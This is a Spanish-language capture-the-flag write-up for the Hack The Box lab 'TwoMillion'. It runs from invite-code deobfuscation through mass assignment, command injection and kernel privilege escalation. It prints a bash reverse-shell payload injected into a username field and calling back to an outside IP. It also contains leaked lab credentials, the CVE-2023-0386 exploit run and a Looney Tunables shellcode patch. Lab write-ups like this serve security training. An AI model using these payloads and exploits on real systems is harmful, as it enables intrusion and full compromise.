---
Estado: Completado
Plataforma: Hack The Box
SO: Linux
Dificultad: Fácil
VectorInicial: Código de invitación hackeable (JS ofuscado → ROT13 → Base64) → registro → mass assignment a admin → command injection
ServicioInicial: HTTP (clon del panel antiguo de HackTheBox, PHP + nginx)
PuertoInicial: 80
Credenciales:
  - admin: SuperDuperPass123
Usuarios:
  - nexusop (cuenta creada en la app)
  - admin
  - root
Privesc: CVE-2023-0386 (OverlayFS/FUSE) — alternativa CVE-2023-4911 "Looney Tunables" (GLIBC_TUNABLES)
Tecnicas:
  - Enumeración de puertos y servicios
  - Descubrimiento de vhost por redirección
  - Deofuscación de JavaScript empaquetado (packer eval)
  - Decodificación ROT13 y Base64 encadenadas
  - Abuso de lógica de generación de invite code
  - Enumeración de rutas de API vía endpoint autodocumentado
  - Mass assignment (escalada de privilegio de usuario a admin)
  - Command injection en parámetro de nombre de usuario
  - Reutilización de credenciales filtradas en .env
  - Explotación de CVE de kernel (OverlayFS) para escalada a root
  - Preparación de PoC de Looney Tunables (parcheo manual de libc con shellcode)
Herramientas:
  - nmap
  - curl
  - git / gcc / readelf / objcopy / as / ld
  - ssh / scp / expect
  - netcat
Fecha: 2026-09-05
---
<img width="300" alt="TwoMillion" src="img/twomillion.png" />

Arrancamos con el escaneo de puertos completo sobre el objetivo.

```bash
 nmap -p- --min-rate=3000 -T4 10.129.122.4

PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

```bash
 nmap -p22,80 -sC -sV 10.129.122.4

22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.1
80/tcp open  http    nginx
|_http-title: Did not follow redirect to http://2million.htb/
```

Solo dos puertos, pero el HTTP ya nos da la pista: redirige a un vhost, `2million.htb`. Lo resolvemos con `--resolve` en curl (sin tocar `/etc/hosts`) y aterrizamos en un clon del panel antiguo de HackTheBox, con su típico flujo de **código de invitación** para poder registrarse.

```bash
 curl -s --resolve 2million.htb:80:10.129.122.4 http://2million.htb/invite
# formulario "Invite Code" que llama a /api/v1/invite/verify vía inviteapi.min.js
```

El JS que gestiona la invitación está empaquetado con el típico packer `eval(function(p,a,c,k,e,d){...})`. Al desofuscarlo aparecen dos funciones: `verifyInviteCode()` (POST a `/api/v1/invite/verify`) y `makeInviteCode()` (POST a `/api/v1/invite/how/to/generate`). Tirando del hilo:

```bash
 curl -s -X POST --resolve 2million.htb:80:10.129.122.4 http://2million.htb/api/v1/invite/how/to/generate

{"data":{"data":"Va beqre gb trarengr...","enctype":"ROT13"},"hint":"Data is encrypted..."}
```

Rotando el mensaje (ROT13) obtenemos la siguiente pista: hay que hacer `POST` a `/api/v1/invite/generate`.

```bash
 curl -s -X POST --resolve 2million.htb:80:10.129.122.4 http://2million.htb/api/v1/invite/generate

{"data":{"code":"UDNMT0ItRUJaWFotNVJKMUstNjUzMDc=","format":"encoded"}}

 echo "UDNMT0ItRUJaWFotNVJKMUstNjUzMDc=" | base64 -d
P3LOB-EBZXZ-5RJ1K-65307
```

Con el código verificado (`/api/v1/invite/verify`) nos registramos y logueamos contra la API (`code`, `username`, `email`, `password`, `password_confirmation` como formulario, no JSON — el propio HTML de `/register` lo delata):

```bash
 curl -s -X POST -c cookies.txt --resolve 2million.htb:80:10.129.122.4 \
  --data-urlencode "code=P3LOB-EBZXZ-5RJ1K-65307" \
  --data-urlencode "username=nexusop" \
  --data-urlencode "email=nexus@2million.htb" \
  --data-urlencode "password=P@ssw0rd123!" \
  --data-urlencode "password_confirmation=P@ssw0rd123!" \
  http://2million.htb/api/v1/user/register
# 302 -> /login
```

Ya autenticados, el propio `/api/v1` devuelve la lista completa de rutas — un autodocumentado que nos ahorra fuzzing:

```bash
 curl -s -b cookies.txt --resolve 2million.htb:80:10.129.122.4 http://2million.htb/api/v1

"admin":{
  "GET":{"/api/v1/admin/auth":"Check if user is admin"},
  "POST":{"/api/v1/admin/vpn/generate":"Generate VPN for specific user"},
  "PUT":{"/api/v1/admin/settings/update":"Update user settings"}
}
```

`PUT /api/v1/admin/settings/update` no debería ser accesible para un usuario normal, pero no comprueba el rol antes de aplicar el body recibido: **mass assignment** de manual.

```bash
 curl -s -X PUT -b cookies.txt --resolve 2million.htb:80:10.129.122.4 \
  -d '{"email":"nexus@2million.htb","is_admin":1}' \
  http://2million.htb/api/v1/admin/settings/update

{"id":13,"username":"nexusop","is_admin":1}
```

Con `is_admin` en 1, `POST /api/v1/admin/vpn/generate` queda disponible. Ese endpoint recibe un `username` y lo mete, sin sanear, en un comando de sistema para generar el `.ovpn` — **command injection** directa.

```bash
 curl -s -X POST -b cookies.txt --resolve 2million.htb:80:10.129.122.4 \
  --data-raw '{"username":"ubuntu; bash -c '"'"'bash -i >& /dev/tcp/10.10.14.235/4444 0>&1'"'"' #"}' \
  http://2million.htb/api/v1/admin/vpn/generate
```

```bash
 nc -lvnp 4444
connect to [10.10.14.235] from (UNKNOWN) [10.129.122.4] 39482
www-data@2million:~/html$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Shell como `www-data`. El propio directorio web tiene el típico `.env` con credenciales de base de datos en claro:

```bash
www-data@2million:~/html$ cat .env
DB_HOST=127.0.0.1
DB_DATABASE=htb_prod
DB_USERNAME=admin
DB_PASSWORD=SuperDuperPass123
```

`admin` es también un usuario del sistema (`/etc/passwd` lo confirma, con shell válida), y la contraseña está reutilizada:

```bash
 ssh admin@10.129.122.4
Password: SuperDuperPass123

admin@2million:~$ id
uid=1000(admin) gid=1000(admin) groups=1000(admin)
admin@2million:~$ cat user.txt
[flag omitida]
```

Para root, el kernel es la pista: `5.15.70-051570-generic` en Ubuntu 22.04.2, vulnerable a **CVE-2023-0386**, un fallo en OverlayFS/FUSE que permite mover un fichero a través de un overlay conservando el owner y los bits SetUID. El propio buzón de `admin` (`You have mail`) confirma que era un problema conocido internamente:

```
From: ch4p <ch4p@2million.htb>
Subject: Urgent: Patch System OS

[...] That one in OverlayFS / FUSE looks nasty. We can't get popped by that.
```

Compilamos el PoC público directamente en el objetivo (tiene `gcc`, `libfuse-dev` y `libcap-dev` instalados) y lo ejecutamos en dos pasos: primero el sistema de ficheros FUSE en segundo plano, luego el exploit.

```bash
admin@2million:/tmp/cve$ make
admin@2million:/tmp/cve$ (nohup ./fuse ./ovlcap/lower ./gc > /tmp/fuse.log 2>&1 &) ; sleep 2 ; ./exp

[+] mount success
-rwsrwxrwx 1 nobody nogroup 16096 Jan  1  1970 file
[+] exploit success!

root@2million:/tmp/cve# id
uid=0(root) gid=0(root) groups=0(root),1000(admin)
root@2million:/tmp/cve# cat /root/root.txt
[flag omitida]
```

Root confirmado. El laboratorio también contempla una vía alternativa de escalada: la propia versión de **GLIBC (2.35-0ubuntu3.1)** es vulnerable a **CVE-2023-4911** ("Looney Tunables"), un desbordamiento de buffer en el parseo de la variable de entorno `GLIBC_TUNABLES` por parte del cargador dinámico de glibc. Llegamos a preparar esa ruta como ejercicio adicional: extrajimos la libc real del objetivo, parcheamos a mano (con `as`/`objcopy`, sin depender de `pwntools` por falta de toolchain de compilación en el laboratorio) el punto de entrada `__libc_start_main` con un shellcode `setuid(0)+setgid(0)+execve("/bin/sh")`, y lanzamos el PoC público contra `/usr/bin/su` explotando el envenenamiento de `DT_RPATH`. El camino es correcto y quedó corriendo varios minutos en segundo plano sin llegar a acertar la carrera de memoria antes de cerrar el laboratorio — es un bug probabilístico que puede necesitar cientos o miles de intentos según el layout de ASLR, y root ya estaba conseguido por la vía de OverlayFS.

**Reflexión:** máquina muy encadenada para ser "Fácil", con un guiño directo a la propia historia de HackTheBox (el hackeo real del código de invitación del panel original). Lo más interesante no es ningún paso aislado, sino la acumulación: un JS ofuscado que esconde una pista en ROT13 que a su vez apunta a un endpoint que devuelve Base64, un endpoint de "actualizar mis propios datos" que en realidad acepta cualquier campo del modelo (incluido `is_admin`), y un generador de configuración VPN que concatena un parámetro de usuario directamente en un comando de shell. Tres fallos de diseño completamente distintos —lógica de negocio, mass assignment y command injection— que por separado ya serían serios, y que aquí además desembocan en credenciales reutilizadas y un kernel sin parchear. Buen recordatorio de que "Fácil" describe la dificultad de cada paso individual, no la longitud de la cadena.
